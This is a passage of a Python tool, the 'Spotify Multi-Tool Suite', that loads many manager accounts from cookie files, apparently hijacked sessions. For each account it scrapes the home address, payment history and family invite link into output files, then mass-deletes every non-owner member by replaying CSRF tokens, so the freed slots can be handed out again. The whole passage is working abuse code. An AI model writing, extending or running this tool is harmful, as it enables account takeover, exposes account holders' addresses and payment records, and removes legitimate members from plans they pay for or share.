            print(center_line(f"{RED_BRIGHT}[!] No manager file found at results/manager.txt!{RESET}"))
            print(center_line(f"{YELLOW_BR}[*] Run /check first to generate manager.txt.{RESET}"))
            wait_for_enter()
            return

    accounts = parse_accounts_from_file(input_file)
    total = len(accounts)
    print(center_line(f"{GREEN_BRIGHT}[*] Loaded {total} manager accounts from {os.path.basename(input_file)}.{RESET}") + "\n")

    links_results = []
    success_count = 0
    full_count = 0

    for idx, acc in enumerate(accounts, 1):
        r = generate_link_for_manager(idx, total, acc)
        links_results.append(r)

        if r["status"] == "SUCCESS":
            success_count += 1
            is_full = r["available_slots"] == 0
            if is_full:
                full_count += 1
            card_status = "FULL" if is_full else "MANAGER"
            slot_note = f"{r['members_count']}/{r['capacity']} (FULL)" if is_full else f"{r['available_slots']} Free Slots"

            print_card_box(
                title=f"[{idx}/{total}] {r['email']}",
                lines=[
                    ("Address", r["address"]),
                    ("Capacity", f"{r['members_count']} / {r['capacity']}"),
                    ("Slots", slot_note),
                    ("Invite Link", r["invite_link"]),
                    ("Upcoming", r["upcoming_payment"]),
                ],
                status=card_status,
                payment_history=r.get("payment_history", [])
            )
        else:
            print_card_box(
                title=f"[{idx}/{total}] {r['email']}",
                lines=[("Status", "Session Expired or Inactive Plan")],
                status="EXPIRED"
            )

    # Save outputs
    with open(LINKS_TXT_FILE, "w", encoding="utf-8") as f:
        for r in links_results:
            if r["status"] == "SUCCESS":
                f.write(f"Email: {r['email']}\n")
                f.write(f"Address: {r['address']}\n")
                f.write(f"Slots: {r['available_slots']} Free / {r['capacity']} Max\n")
                f.write(f"Link: {r['invite_link']}\n")
                f.write(f"Upcoming Payment: {r.get('upcoming_payment', 'None')}\n")
                f.write("Payment History:\n")
                hist = r.get("payment_history", [])
                if hist:
                    for i, h in enumerate(hist):
                        is_last = (i == len(hist) - 1)
                        branch = "└── " if is_last else "├── "
                        f.write(f"  {branch}Date: {h.get('date', 'N/A')} | Item: {h.get('item', 'N/A')} | Amount: {h.get('amount', 'N/A')} | Status: {h.get('status', 'N/A')}\n")
                else:
                    f.write("  └── (No payment history found)\n")
                f.write("=" * 60 + "\n\n")

    with open(LINKS_JSON_FILE, "w", encoding="utf-8") as f:
        json.dump(links_results, f, indent=2, ensure_ascii=False)

    print_summary_box(
        "LINK GENERATION SUMMARY",
        [
            f"  Total Managers Processed : {WHITE_BOLD}{total:<12}{RESET}",
            f"  Active Links Extracted   : {GREEN_BRIGHT}{success_count:<12}{RESET}",
            f"  Plans with 0 Free Slots  : {YELLOW_BR}{full_count:<12}{RESET}",
            f"  Results Exported To      : {CYAN_BRIGHT}results/links.txt & .json{RESET}",
        ],
        border_color=GREEN_BRIGHT,
    )
    wait_for_enter()


# ---------------------------------------------------------------------------
# OPTION 3: CLEAN FAMILY MEMBERS (remove.py with CSRF Rotation Fix)
# ---------------------------------------------------------------------------
def inspect_manager_hub(session: requests.Session) -> dict:
    url = "https://www.spotify.com/family/home-hub/"
    resp = session.get(url, allow_redirects=True, timeout=12)

    if "login" in resp.url or resp.status_code != 200:
        return {"status": "EXPIRED", "error": f"Session expired (HTTP {resp.status_code})"}

    soup = BeautifulSoup(resp.text, "html.parser")
    tag = soup.find("script", id="__NEXT_DATA__")
    if not tag or not tag.string:
        return {"status": "ERROR", "error": "Missing Next.js hydration data"}

    data = json.loads(tag.string)
    props = data.get("props", {})
    csrf = props.get("csrfToken")
    hub = props.get("pageProps", {}).get("homeHubData", {})

    if not hub:
        return {"status": "ERROR", "error": "Not a manager account"}

    capacity = int(hub.get("maxCapacity", 6))
    members = hub.get("members", [])
    joined = len(members)
    free = max(0, capacity - joined)
    master = next((m for m in members if m.get("isMaster")), None)
    removable = [m for m in members if not m.get("isMaster")]

    return {
        "status": "SUCCESS",
        "hub_url": resp.url,
        "csrf_token": csrf,
        "capacity": capacity,
        "joined_count": joined,
        "free_slots": free,
        "manager_name": master.get("name") if master else "Manager",
        "removable_members": removable,
    }


def remove_member_robust(session: requests.Session, csrf_token: str, hub_url: str, member_id: str) -> tuple[bool, str]:
    """Sends DELETE request with dynamic token rotation & 401 handshake retry."""
    api_url = f"https://www.spotify.com/api/family/remove-member/{member_id}/"
    headers = {
        "x-csrf-token": csrf_token,
        "Referer": hub_url,
        "Origin": "https://www.spotify.com",
        "Accept": "application/json, text/plain, */*",
    }

    resp = session.delete(api_url, headers=headers, timeout=12)
    next_csrf = resp.headers.get("x-csrf-token") or csrf_token

    # Handle Spotify CSRF handshake challenge (HTTP 401 with x-csrf-valid: false)
    if resp.status_code == 401 and resp.headers.get("x-csrf-valid") == "false" and resp.headers.get("x-csrf-token"):
        next_csrf = resp.headers.get("x-csrf-token")
        headers["x-csrf-token"] = next_csrf
        resp = session.delete(api_url, headers=headers, timeout=12)
        next_csrf = resp.headers.get("x-csrf-token") or next_csrf

    return resp.status_code == 200, next_csrf


def run_clean_family():
    clear_console()
    render_banner()
    print(center_line(f"{WHITE_BOLD}>>> RUNNING /remove: CLEAN FAMILY MEMBERS{RESET}") + "\n")

    input_file = DEFAULT_MANAGER_FILE
    if not os.path.exists(input_file):
        alt = os.path.join(SCRIPT_DIR, "manager.txt")
        if os.path.exists(alt):
            input_file = alt
        else:
            print(center_line(f"{RED_BRIGHT}[!] No manager file found at results/manager.txt!{RESET}"))
            wait_for_enter()
            return

    accounts = parse_accounts_from_file(input_file)
    print(center_line(f"{GREEN_BRIGHT}[*] Found {len(accounts)} manager account(s). Inspecting plans...{RESET}") + "\n")

    plan_data = []
    total_joined = 0
    total_cap = 0
    total_free = 0
    total_removable = 0

    for idx, acc in enumerate(accounts, 1):
        session = create_spotify_session(acc["cookies"])
        raw = acc.get("raw", "")
        email = "Unknown"
        em = re.search(r"Email:\s*([^\r\n]+)", raw)
        if em:
            email = em.group(1).strip()

        info = inspect_manager_hub(session)
        info["index"] = idx
        info["email"] = email
        info["session"] = session

        if info["status"] == "SUCCESS":
            joined = info["joined_count"]
            cap = info["capacity"]
            free = info["free_slots"]
            rem_count = len(info["removable_members"])

            total_joined += joined
            total_cap += cap
            total_free += free
            total_removable += rem_count

            member_names = ", ".join([m.get("name", "User") for m in info["removable_members"]]) or "(None)"
            print_card_box(
                title=f"[{idx}/{len(accounts)}] {info['manager_name']} ({email})",
                lines=[
                    ("Members", f"{joined} / {cap}"),
                    ("Free Slots", f"{free} Available"),
                    ("To Remove", f"{rem_count} member(s): {member_names}"),
                ],
                status="FULL" if free == 0 else "MANAGER"
            )
        else:
            print(center_line(f"{RED_BRIGHT}[!] Manager [{idx}] {email} -> {info.get('error')}{RESET}\n"))

        plan_data.append(info)

    print_summary_box(
        "FAMILY PLANS OVERALL SUMMARY",
        [
            f"  Total Manager Accounts : {WHITE_BOLD}{len(accounts):<12}{RESET}",
            f"  Total Joined Members   : {WHITE_BOLD}{total_joined} / {total_cap:<8}{RESET}",
            f"  Total Free Slots       : {CYAN_BRIGHT}{total_free:<12}{RESET}",
            f"  Removable Members      : {RED_BRIGHT}{total_removable:<12}{RESET} (all non-owners)",
        ],
        border_color=GREEN_BRIGHT,
    )

    if total_removable == 0:
        print(center_line(f"{GREEN_BRIGHT}[+] All family plans already have 0 extra members! Nothing to remove.{RESET}"))
        wait_for_enter()
        return

    print(center_line(f"{YELLOW_BR}[?] Ready to remove all {total_removable} members across all manager accounts.{RESET}"))
    choice = input(center_line(f"{WHITE_BOLD}Remove all members from all family? (y/n): {RESET}")).strip().lower()

    if choice != "y":
        print("\n" + center_line(f"{GRAY}[*] Operation cancelled. No members were removed.{RESET}"))
        wait_for_enter()
        return

    print("\n" + center_line(f"{GREEN_BRIGHT}{BOLD}>>> STARTING MEMBER REMOVALS...{RESET}") + "\n")
    success_count = 0
    fail_count = 0

    term_w = get_terminal_width()
    box_w = 84 if term_w >= 92 else 74
    margin = " " * max(0, (term_w - box_w) // 2)

    for item in plan_data:
        if item.get("status") != "SUCCESS":
            continue
        removable = item.get("removable_members", [])
        if not removable:
            continue

        print(f"{margin}{WHITE_BOLD}[*] Manager: {item['manager_name']} ({item['email']}){RESET}")
        sess = item["session"]
        csrf = item["csrf_token"]
        hub_url = item["hub_url"]

        for m in removable:
            m_id = m.get("id")
            m_name = m.get("name") or m.get("username") or "Member"
            print(f"{margin}    [-] Removing: {WHITE_BOLD}{m_name:<20}{RESET} ... ", end="", flush=True)

            ok, csrf = remove_member_robust(sess, csrf, hub_url, m_id)
            if ok:
                print(f"{GREEN_BRIGHT}SUCCESS [✓]{RESET}")
                success_count += 1
            else:
                print(f"{RED_BRIGHT}FAILED [✗]{RESET}")
                fail_count += 1
        print()

    print_summary_box(
        "REMOVAL RESULT SUMMARY",
        [
            f"  Successfully Removed : {GREEN_BRIGHT}{success_count:<12}{RESET}",
            f"  Failed Removals      : {RED_BRIGHT}{fail_count:<12}{RESET}",
            f"  Slots Freed Up       : {CYAN_BRIGHT}{success_count:<12}{RESET}",
        ],
        border_color=GREEN_BRIGHT,
    )
    print(center_line(f"{GREEN_BRIGHT}[+] Done! You can now select /link-gen to generate fresh invite links.{RESET}"))
    wait_for_enter()


# ---------------------------------------------------------------------------
# MAIN INTERACTIVE MENU
# ---------------------------------------------------------------------------
def main():
    center_console_window()
    options = [
        ("check", "/check    - Check cookies & account details"),
        ("link-gen", "/link-gen - Generate family invite links"),
        ("remove", "/remove   - Clean inactive family members"),
        ("exit", "/exit     - Exit program"),
    ]
    selected_index = 0
    max_label_w = max(len(opt[1]) for opt in options)

    while True:
        clear_console()
        render_banner()

        term_w = get_terminal_width()
        menu_block_w = max_label_w + 6
        margin = " " * max(0, (term_w - menu_block_w) // 2)

        prompt_str = f"{WHITE_BOLD}Use ↑ / ↓ Arrow Keys & Enter to Select:{RESET}"
        print(center_line(prompt_str) + "\n")

        for idx, (cmd_id, label) in enumerate(options):
            if idx == selected_index:
                print(f"{margin}{BG_ACTIVE}  ►  {label:<{max_label_w}} {RESET}")
            else:
                print(f"{margin}     {label:<{max_label_w}}")
        print()

        key = read_nav_key()

        if key == "UP":
            selected_index = (selected_index - 1) % len(options)
        elif key == "DOWN":
            selected_index = (selected_index + 1) % len(options)
        elif key in ("ENTER", "1", "2", "3", "4", "c", "l", "r", "q"):
            if key == "ENTER":
                cmd = options[selected_index][0]
            elif key in ("1", "c"):
                cmd = "check"
            elif key in ("2", "l"):
                cmd = "link-gen"
            elif key in ("3", "r"):
                cmd = "remove"
            elif key in ("4", "q"):
                cmd = "exit"
            else:
                cmd = "exit"

            if cmd == "check":
                run_check_cookies()
            elif cmd == "link-gen":
                run_link_generator()
            elif cmd == "remove":
                run_clean_family()
            elif cmd == "exit":
                clear_console()
                print()
                print(center_line(f"{GREEN_BRIGHT}[*] Goodbye! Thanks for using Spotify Multi-Tool Suite.{RESET}"))
                print()
                sys.exit(0)
        elif key == "QUIT":
            clear_console()
            sys.exit(0)


if __name__ == "__main__":
    main()
